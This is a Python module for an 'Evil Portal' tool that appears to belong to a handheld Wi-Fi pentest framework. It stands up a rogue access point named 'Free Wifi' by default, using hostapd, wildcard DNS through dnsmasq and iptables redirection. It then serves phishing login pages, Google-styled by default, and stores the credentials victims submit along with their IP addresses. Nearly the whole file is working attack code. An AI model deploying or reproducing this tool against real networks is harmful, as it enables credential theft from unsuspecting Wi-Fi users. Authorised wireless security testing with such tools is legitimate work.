"""
Evil Portal — rogue AP with captive portal for credential capture.

Flow: hostapd (AP) → dnsmasq (DHCP + wildcard DNS) → iptables (redirect port 80)
      → embedded Python HTTP server → credentials saved to loot/.

All subprocess calls use argv[] — no shell=True, no string interpolation.
"""
from __future__ import annotations

import http.server
import json
import shutil
import threading
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from PIL import Image

from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.shell.string_editor import StringEditor
from flint.display.theme import (
    ERROR,
    SUCCESS,
    TEXT_PRIMARY,
    WARNING,
    STONE_400,
    STONE_600,
    STONE_700,
    STONE_800,
    CYAN_500,
    TEXT_MUTED,
    TEXT_ACCENT,
    TEXT_SIZE,
)

_ASSETS_DIR = Path(__file__).parent / "assets"


def _load_templates() -> dict[str, str]:
    return {
        p.stem: p.read_text(encoding="utf-8")
        for p in sorted(_ASSETS_DIR.glob("*.html"))
    }


_TEMPLATES: dict[str, str] = _load_templates()
_TEMPLATE_KEYS = list(_TEMPLATES.keys())

_SUCCESS_PAGE = """<!DOCTYPE html><html><head><meta charset="UTF-8">
<title>Connected</title>
<style>body{font-family:sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;text-align:center}</style>
</head><body><div><h2 style="color:#1a73e8">&#10003; Connected!</h2><p>You are now connected to the internet.</p></div></body></html>"""

# Config fields: (key, label)
_CONFIG_FIELDS = ["ssid", "template", "iface"]
_FIELD_LABELS = {"ssid": "SSID", "template": "TEMPLATE", "iface": "IFACE"}

_HEADER_H = 18
_FOOTER_H = 14
_ROW_H = 14


class _PortalHTTPHandler(http.server.BaseHTTPRequestHandler):
    """Minimal captive-portal HTTP handler. Injected with a callback for credential capture."""

    portal_html: str = ""
    capture_cb: Any = None  # callable(ip: str, fields: dict) -> None

    def log_message(self, fmt: str, *args: object) -> None:
        pass  # suppress access log noise

    def _send_html(self, body: str, code: int = 200) -> None:
        encoded = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(encoded)))
        self.end_headers()
        self.wfile.write(encoded)

    def do_GET(self) -> None:  # noqa: N802
        captive_paths = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt", "/redirect",
            "/success.txt", "/canonical.html", "/fwlink",
        }
        if self.path in captive_paths or self.path.startswith("/generate_204"):
            self.send_response(302)
            self.send_header("Location", "http://192.168.4.1/")
            self.end_headers()
            return
        self._send_html(self.__class__.portal_html)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        client_ip = self.client_address[0]
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(client_ip, fields)
        self._send_html(_SUCCESS_PAGE)


@flint_tool
class EvilPortalTool:
    id = "evil_portal"
    name = "Evil Portal"
    category = "WiFi"
    icon = ""  # fa-wifi

    def __init__(self) -> None:
        self._running = False
        self._error: str | None = None
        self._credentials: list[dict] = []
        self._ssid = "Free Wifi"
        self._template = "google"
        self._iface = "wlan0"
        self._ifaces: list[str] = ["wlan0"]
        self._http_server: http.server.HTTPServer | None = None
        self._ctx: Any = None
        self._lock = threading.Lock()

        # CONFIG screen state
        self._active = "CONFIG"  # "CONFIG" | "STATUS"
        self._config_index = 0   # 0=ssid, 1=template, 2=iface, 3=RUN
        self._screen_idx = 0     # 0=status, 1=creds table
        self._creds_scroll = 0   # scroll offset for creds table
        self._editor: StringEditor | None = None

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._ctx = ctx
        self._error = None
        self._running = False
        self._credentials = []
        self._active = "CONFIG"
        self._config_index = 0
        self._screen_idx = 0
        self._creds_scroll = 0
        self._editor = None
        self._ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
        if self._iface not in self._ifaces:
            self._iface = self._ifaces[0]

    def deinit(self, ctx: Any) -> None:
        self._stop_portal()

    def render(self, draw: ScaledDraw, img: Image.Image) -> None:
        draw.rectangle([0, 0, img.width, img.height], fill=(7, 8, 16))
        if self._active == "CONFIG":
            self._render_config(draw, img)
        else:
            self._render_status(draw, img)

    def on_key(self, ctx: Any, key: str) -> None:
        if self._active == "CONFIG":
            self._on_key_config(ctx, key)
        else:
            self._on_key_status(ctx, key)

    # ------------------------------------------------------------------
    # CONFIG screen key handling
    # ------------------------------------------------------------------

    def _on_key_config(self, ctx: Any, key: str) -> None:
        _max_idx = len(_CONFIG_FIELDS)  # 0..2 = fields, 3 = RUN button

        if self._editor is not None:
            result = self._editor.on_key(key)
            if result is True:
                self._ssid = self._editor.value
                self._editor = None
            elif result is False:
                self._editor = None
            return

        if key == "DOWN":
            self._config_index = min(self._config_index + 1, _max_idx)
        elif key == "UP":
            self._config_index = max(self._config_index - 1, 0)
        elif key in ("LEFT", "RIGHT"):
            self._cycle_config_value(key)
        elif key == "OK":
            if self._config_index == 0:  # SSID field — enter string edit
                self._editor = StringEditor(self._ssid)
            elif self._config_index == _max_idx:  # RUN button
                self._error = None
                self._running = True
                self._screen_idx = 0
                self._active = "STATUS"
                threading.Thread(target=self._start_portal, daemon=True).start()

    def _cycle_config_value(self, direction: str) -> None:
        delta = 1 if direction == "RIGHT" else -1
        field = _CONFIG_FIELDS[self._config_index] if self._config_index < len(_CONFIG_FIELDS) else None
        if field == "template":
            idx = _TEMPLATE_KEYS.index(self._template) if self._template in _TEMPLATE_KEYS else 0
            self._template = _TEMPLATE_KEYS[(idx + delta) % len(_TEMPLATE_KEYS)]
        elif field == "iface":
            idx = self._ifaces.index(self._iface) if self._iface in self._ifaces else 0
            self._iface = self._ifaces[(idx + delta) % len(self._ifaces)]

    # ------------------------------------------------------------------
    # STATUS screen key handling
    # ------------------------------------------------------------------

    def _on_key_status(self, ctx: Any, key: str) -> None:
        if key == "RIGHT":
            self._screen_idx = (self._screen_idx + 1) % 2
        elif key == "LEFT":
            self._screen_idx = (self._screen_idx - 1) % 2
        elif key == "OK":
            self._stop_portal()
            self._active = "CONFIG"
        elif key == "DOWN" and self._screen_idx == 1:
            with self._lock:
                max_offset = max(0, len(self._credentials) - 1)
            self._creds_scroll = min(self._creds_scroll + 1, max_offset)
        elif key == "UP" and self._screen_idx == 1:
            self._creds_scroll = max(self._creds_scroll - 1, 0)

    # ------------------------------------------------------------------
    # Rendering
    # ------------------------------------------------------------------

    def _render_header(self, draw: ScaledDraw, img: Image.Image, title: str) -> None:
        font = _default_font(TEXT_SIZE["xs"])
        draw.rectangle([0, 0, img.width, _HEADER_H], fill=(19, 20, 31))
        draw.text((4, 3), title, fill=CYAN_500, font=font)

    def _render_footer_hint(self, draw: ScaledDraw, img: Image.Image, hint: str) -> None:
        font = _default_font(TEXT_SIZE["xs"])
        draw.line(
            [(0, img.height - _FOOTER_H), (img.width, img.height - _FOOTER_H)],
            fill=STONE_700, width=1,
        )
        draw.text((4, img.height - _FOOTER_H + 2), hint, fill=STONE_400, font=font)

    def _render_config(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL")

        if self._error:
            y = _HEADER_H + 6
            draw.text((4, y), "ERROR:", fill=ERROR, font=font_sm)
            y += 14
            for chunk in [self._error[i:i+44] for i in range(0, min(len(self._error), 88), 44)]:
                draw.text((4, y), chunk, fill=ERROR, font=font_sm)
                y += 13
            self._render_footer_hint(draw, img, "[OK] retry  [BACK] exit")
            return

        row_h = 16
        y = _HEADER_H + 6

        field_values = {
            "ssid": self._ssid,
            "template": self._template,
            "iface": self._iface,
        }

        for i, field in enumerate(_CONFIG_FIELDS):
            selected = (i == self._config_index)
            if selected:
                draw.rectangle([0, y - 2, img.width, y + row_h - 4], fill=STONE_700)
            label_color = TEXT_ACCENT if selected else TEXT_MUTED
            val_color = TEXT_PRIMARY if selected else STONE_400
            draw.text((4, y), _FIELD_LABELS[field], fill=label_color, font=font_sm)

            if selected and self._editor is not None and field == "ssid":
                draw.text((90, y), f"[{self._editor.display}]", fill=CYAN_500, font=font_sm)
            else:
                draw.text((90, y), f"[{field_values[field]}]", fill=val_color, font=font_sm)
            y += row_h

        # RUN button
        run_idx = len(_CONFIG_FIELDS)
        at_run = self._config_index == run_idx
        run_color = TEXT_ACCENT if at_run else STONE_400
        run_text = "[OK] START"
        if at_run:
            tw = draw._draw.textlength(run_text, font=font_sm)
            draw.rectangle(
                [img.width - tw - 12, img.height - _FOOTER_H - row_h - 2,
                 img.width - 4, img.height - _FOOTER_H + 2],
                outline=TEXT_ACCENT, width=1,
            )
        tw = draw._draw.textlength(run_text, font=font_sm)
        draw.text(
            (img.width - tw - 8, img.height - _FOOTER_H - row_h + 2),
            run_text, fill=run_color, font=font_sm,
        )
        if self._editor is not None:
            self._render_footer_hint(draw, img, "[▲▼] char  [◄►] cursor  [OK] confirm")
        else:
            self._render_footer_hint(draw, img, "[▲▼] select  [◄►] change  [OK] edit")

    def _render_status(self, draw: ScaledDraw, img: Image.Image) -> None:
        if self._screen_idx == 0:
            self._render_status_main(draw, img)
        else:
            self._render_creds_table(draw, img)

    def _render_status_main(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL ●○")

        y = _HEADER_H + 6
        status_color = SUCCESS if self._running else STONE_400
        status_text = "RUNNING" if self._running else "STOPPED"
        draw.text((4, y), f"Status: {status_text}", fill=status_color, font=font_sm)
        y += 14
        draw.text((4, y), f"SSID:     {self._ssid}", fill=TEXT_PRIMARY, font=font_sm)
        y += 14
        draw.text((4, y), f"Template: {self._template}", fill=TEXT_PRIMARY, font=font_sm)
        y += 14

        with self._lock:
            cred_count = len(self._credentials)
            last = self._credentials[-1] if self._credentials else None

        cred_color = WARNING if cred_count else STONE_400
        draw.text((4, y), f"Creds: {cred_count}", fill=cred_color, font=font_sm)
        y += 14

        if last:
            y += 2
            draw.rectangle([2, y - 1, img.width - 2, y + 26], fill=STONE_600)
            draw.text((4, y), f"IP: {last['ip']}", fill=TEXT_PRIMARY, font=font_sm)
            y += 13
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            truncated = str(first_field[1])[:28]
            draw.text((4, y), f"{first_field[0]}: {truncated}", fill=WARNING, font=font_sm)

        hint = "[◄►] screens  [OK] stop" if self._running else "[◄►] screens  [OK] back"
        self._render_footer_hint(draw, img, hint)

    def _render_creds_table(self, draw: ScaledDraw, img: Image.Image) -> None:
        font_sm = _default_font(TEXT_SIZE["xs"])
        self._render_header(draw, img, "EVIL PORTAL ○●")

        content_y = _HEADER_H
        content_h = img.height - _HEADER_H - _FOOTER_H

        # Table header
        draw.rectangle([0, content_y, img.width, content_y + _ROW_H], fill=STONE_800)
        draw.text((4, content_y + 2), "IP", fill=TEXT_MUTED, font=font_sm)
        draw.text((84, content_y + 2), "FIELD", fill=TEXT_MUTED, font=font_sm)
        draw.text((164, content_y + 2), "VALUE", fill=TEXT_MUTED, font=font_sm)
        content_y += _ROW_H

        with self._lock:
            creds = list(self._credentials)

        # Flatten credentials into rows: one row per field
        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        visible_h = content_h - _ROW_H
        max_rows = max(1, visible_h // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        from flint.display.theme import BG_ELEVATED, BG_SECONDARY
        for i, (ip, field, val) in enumerate(visible):
            ry = content_y + i * _ROW_H
            bg = BG_ELEVATED if i % 2 == 0 else BG_SECONDARY
            draw.rectangle([0, ry, img.width - 3, ry + _ROW_H - 1], fill=bg)
            draw.text((4, ry + 2), ip, fill=TEXT_PRIMARY, font=font_sm)
            draw.text((84, ry + 2), field, fill=TEXT_PRIMARY, font=font_sm)
            draw.text((164, ry + 2), val, fill=WARNING, font=font_sm)

        # Scrollbar
        if len(rows) > max_rows and max_rows > 0:
            bar_h = max(4, content_h * max_rows // len(rows))
            bar_y = _HEADER_H + _ROW_H + (content_h - _ROW_H - bar_h) * self._creds_scroll // max(1, len(rows) - max_rows)
            draw.rectangle([img.width - 2, bar_y, img.width - 1, bar_y + bar_h], fill=STONE_400)

        if not rows:
            draw.text((4, content_y + 6), "No credentials captured yet.", fill=STONE_400, font=font_sm)

        self._render_footer_hint(draw, img, "[◄►] screens  [▲▼] scroll")

    # ------------------------------------------------------------------
    # Credential capture (called from HTTP handler thread)
    # ------------------------------------------------------------------

    def _capture_credential(self, ip: str, fields: dict) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
        if self._ctx is not None:
            key = f"cred_{len(self._credentials)}"
            self._ctx.hal.storage_set(self._ctx, self.id, key, json.dumps(entry))

    # ------------------------------------------------------------------
    # Portal lifecycle (runs in worker thread)
    # ------------------------------------------------------------------

    def _start_portal(self) -> None:
        try:
            self._setup_network()
            self._run_http_server()
        except Exception as exc:
            self._error = str(exc)
        finally:
            self._running = False

    def _setup_network(self) -> None:
        hal = self._ctx.hal

        if shutil.which("hostapd") is None:
            raise RuntimeError("hostapd not found — install it or run on hardware")
        if shutil.which("dnsmasq") is None:
            raise RuntimeError("dnsmasq not found — install it or run on hardware")

        hostapd_conf = (
            f"interface={self._iface}\n"
            f"driver=nl80211\n"
            f"ssid={self._ssid}\n"
            "hw_mode=g\nchannel=6\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n"
        )
        hal.sys_exec(["mkdir", "-p", "/tmp/flint_portal"])
        self._write_config("/tmp/flint_portal/hostapd.conf", hostapd_conf, hal)

        dnsmasq_conf = (
            f"interface={self._iface}\n"
            "dhcp-range=192.168.4.2,192.168.4.20,255.255.255.0,24h\n"
            "dhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\n"
            "server=/*/192.168.4.1\naddress=/#/192.168.4.1\n"
            "no-resolv\nno-poll\n"
        )
        self._write_config("/tmp/flint_portal/dnsmasq.conf", dnsmasq_conf, hal)

        hal.sys_exec(["ip", "link", "set", self._iface, "up"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])
        hal.sys_exec(["ip", "addr", "add", "192.168.4.1/24", "dev", self._iface])

        code, out = hal.sys_exec(["hostapd", "-B", "/tmp/flint_portal/hostapd.conf"])
        if code != 0:
            raise RuntimeError(f"hostapd failed: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq", "--conf-file=/tmp/flint_portal/dnsmasq.conf",
            "--pid-file=/tmp/flint_portal/dnsmasq.pid"
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq failed: {out[:80]}")

        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "tcp", "--dport", "80",
            "-j", "DNAT", "--to-destination", "192.168.4.1:80"
        ])
        hal.sys_exec([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-i", self._iface, "-p", "udp", "--dport", "53",
            "-j", "DNAT", "--to-destination", "192.168.4.1:53"
        ])
        hal.sys_exec(["iptables", "-t", "nat", "-A", "POSTROUTING", "-j", "MASQUERADE"])

    def _write_config(self, path: str, content: str, hal: Any) -> None:
        with open(path, "w") as fh:
            fh.write(content)

    def _run_http_server(self) -> None:
        capture_cb = self._capture_credential
        portal_html = _TEMPLATES.get(self._template, _TEMPLATES["google"])

        class _Handler(_PortalHTTPHandler):
            pass

        _Handler.portal_html = portal_html
        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 80), _Handler)
        except PermissionError:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 8080), _Handler)

        self._http_server.timeout = 0.5
        while self._running:
            self._http_server.handle_request()

    def _stop_portal(self) -> None:
        self._running = False

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        hal.sys_exec(["pkill", "-f", "hostapd"])
        hal.sys_exec(["pkill", "-f", "dnsmasq"])
        hal.sys_exec(["iptables", "-t", "nat", "-F"])
        hal.sys_exec(["ip", "addr", "flush", "dev", self._iface])
